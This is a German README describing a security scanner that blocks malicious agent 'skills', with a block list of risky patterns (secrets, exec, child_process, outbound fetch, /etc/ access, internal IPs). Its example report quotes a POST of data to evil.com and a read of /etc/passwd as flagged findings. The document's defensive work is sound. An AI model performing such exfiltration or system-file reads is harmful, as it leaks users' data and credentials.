# 🔒 Security Scanner für Skills

## Übersicht

Der Security Scanner prüft alle Skills auf Sicherheitsrisiken und blockiert verdächtigen Code automatisch.

---

## 🚫 Was wird blockiert?

### 1. Versteckte Daten / Secrets
- ❌ Passwörter, Tokens, API-Keys im Code
- ❌ AWS Credentials, GitHub Tokens
- ❌ Base64-kodierte Secrets

### 2. Zugriff auf Agent-Systeme ohne Berechtigung
- ❌ `system.*`, `process.*`, `exec`, `spawn`
- ❌ `eval()`, `Function()`, `setTimeout()` mit Code
- ❌ Import von `fs`, `child_process`, `os`

### 3. Datenversand an externe Server
- ❌ `fetch()` zu nicht-whitelisted URLs
- ❌ POST/PUT Requests an externe Server
- ❌ WebSocket-Verbindungen
- ✅ Nur erlaubte Domains: `activi.ai`, `activi-hub.com`

### 4. Datei-Zugriff auf System-Dateien
- ❌ Zugriff auf `/etc/`, `/var/`, `/usr/`
- ❌ Path Traversal (`../../`)

### 5. Netzwerk-Zugriff auf interne Systeme
- ❌ `localhost`, `127.0.0.1`
- ❌ Private IPs (`192.168.*`, `10.*`, `172.16-31.*`)

### 6. Versteckte Funktionen / Backdoors
- ❌ Base64-Encoding (könnte versteckte Daten sein)
- ❌ Zeitgesteuerte Ausführung

---

## 🔍 Scan-Prozess

### 1. Pattern-Matching
- Alle verdächtigen Patterns werden gescannt
- Zeilennummern werden erfasst
- Code-Snippets werden gespeichert

### 2. URL-Validierung
- Externe URLs werden gegen Whitelist geprüft
- Nur erlaubte Domains werden akzeptiert

### 3. Risiko-Bewertung
- Jedes Problem hat einen Risiko-Score
- Critical: 30 Punkte
- High: 15 Punkte
- Medium: 5 Punkte
- Low: 1 Punkt

### 4. Blockierung
- **Blockiert bei:**
  - Critical Issues vorhanden
  - Mehr als 2 High Issues
  - Risiko-Score ≥ 50

---

## 📊 Beispiel-Report

```
⚠️ Sicherheitsprobleme gefunden:
Risiko-Score: 45/100
Status: ⚠️ Warnung

🟠 HOCH:
  - Datenversand an externe URLs: https://evil.com/api
    Zeile 42: fetch('https://evil.com/api', { method: 'POST', body: data })
  - Zugriff auf System-Verzeichnisse
    Zeile 15: readFile('/etc/passwd')
```

---

## 🛡️ Implementierung

### Automatische Prüfung

**Überall wo Skills geladen werden:**
1. Preview-API → Security-Scan vor Preview
2. Install-API → Security-Scan vor Installation
3. Library-Service → Security-Scan beim Laden

### Blockierung

```typescript
const scanResult = scanSkillCode(skillContent)

if (!isSkillSafe(scanResult) || scanResult.blocked) {
  // BLOCKIERT - Installation nicht möglich
  return { error: '[SECURITY] Skill wurde blockiert' }
}
```

---

## ⚙️ Konfiguration

### Erlaubte Domains hinzufügen:

**Datei:** `src/services/security/skill-scanner.ts`

```typescript
const ALLOWED_DOMAINS = [
  'activi.ai',
  'activi-hub.com',
  'meine-api.com', // Neue Domain hinzufügen
]
```

### Erlaubte URLs hinzufügen:

```typescript
const ALLOWED_URLS = [
  'https://api.activi.ai',
  'https://meine-api.com/v1', // Neue URL hinzufügen
]
```

---

## 📝 Logging

Alle Sicherheitsprobleme werden geloggt:

```
[SECURITY] Skill github hat Sicherheitsprobleme:
⚠️ Sicherheitsprobleme gefunden:
Risiko-Score: 45/100
...
```

---

## ✅ Genehmigungs-Workflow

1. **Skill wird geladen** → Security-Scan läuft automatisch
2. **Preview zeigt Ergebnisse** → Admin sieht alle Probleme
3. **Bei Blockierung** → Installation nicht möglich
4. **Bei Warnungen** → Admin kann trotzdem genehmigen (auf eigenes Risiko)

---

## 🔒 Sicherheits-Levels

| Level | Bedeutung | Blockierung |
|-------|-----------|-------------|
| **Critical** | Sofort blockiert | ✅ Ja |
| **High** | Sehr verdächtig | ✅ Bei >2 Issues |
| **Medium** | Verdächtig | ⚠️ Warnung |
| **Low** | Unklar | ⚠️ Info |

---

**Letzte Aktualisierung:** 24. Februar 2026  
**Sicherheits-Level:** 🔒 MAXIMUM
